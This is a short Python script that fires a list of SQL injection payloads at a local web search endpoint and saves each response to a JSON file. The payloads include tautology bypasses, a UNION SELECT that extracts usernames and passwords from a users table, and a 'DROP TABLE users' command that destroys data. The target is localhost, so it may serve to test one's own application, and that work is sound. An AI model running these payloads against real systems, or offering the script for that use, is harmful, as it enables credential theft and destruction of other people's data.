import json
import time
import urllib.request
import urllib.parse
import urllib.error


def execute_tests(base_url, endpoint, method, parameter, tests):
    results = []

    for test in tests:
        data = urllib.parse.urlencode({
            parameter: test
        }).encode("utf-8")

        url = base_url + endpoint

        request = urllib.request.Request(
            url,
            data=data if method == "POST" else None,
            method=method
        )

        start = time.time()

        try:
            with urllib.request.urlopen(request, timeout=15) as response:
                body = response.read().decode("utf-8", errors="replace")
                status = response.status

        except urllib.error.HTTPError as error:
            body = error.read().decode("utf-8", errors="replace")
            status = error.code

        except Exception as error:
            body = str(error)
            status = None

        elapsed = round(time.time() - start, 3)

        results.append({
            "payload": test,
            "status_code": status,
            "response_time": elapsed,
            "response_length": len(body),
            "response_body": body[:1000]
        })

        print("Payload:", test)
        print("Status:", status)
        print("Time:", elapsed, "seconds")
        print("-" * 40)

    return results


if __name__ == "__main__":
    results = execute_tests(
        "http://127.0.0.1:5000",
        "/users/search",
        "POST",
        "term",
        [
            "' OR '1'='1",
            "' AND '1'='1' --",
            "' UNION SELECT username, password FROM users --",
            "'; DROP TABLE users; --",
            "' OR 1=1--"
        ]
    )

    with open("vulnerable_users_search.json", "w") as file:
        json.dump(results, file, indent=4)

    print("Vulnerable results saved.")
